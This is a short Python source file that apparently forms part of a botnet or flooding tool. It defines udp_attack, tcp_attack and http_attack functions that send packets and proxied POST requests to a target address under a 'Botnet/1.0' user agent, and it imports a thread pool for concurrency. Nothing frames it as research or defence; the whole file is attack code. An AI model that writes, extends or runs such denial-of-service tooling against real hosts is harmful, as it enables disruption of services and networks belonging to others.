import socket
import requests
from concurrent.futures import ThreadPoolExecutor

def udp_attack(target_ip, port, data, proxy, timeout=5):
    """Send a UDP packet to the target."""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(timeout)
    s.sendto(data.encode(), (target_ip, port))
    s.close()

def tcp_attack(target_ip, port, data, proxy, timeout=5):
    """Send a TCP packet to the target."""
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(timeout)
    s.connect((target_ip, port))
    s.sendall(data.encode())
    s.close()

def http_attack(target_ip, port, data, proxy, timeout=5):
    """Send an HTTP request to the target."""
    proxy_dict = {"http": f"http://{proxy}", "https": f"http://{proxy}"}
    url = f"http://{target_ip}:{port}/"
    headers = {"User-Agent": "Botnet/1.0"}
    r = requests.post(url, data=data, headers=headers, proxies=proxy_dict, timeout=timeout)
    r.raise_for_status()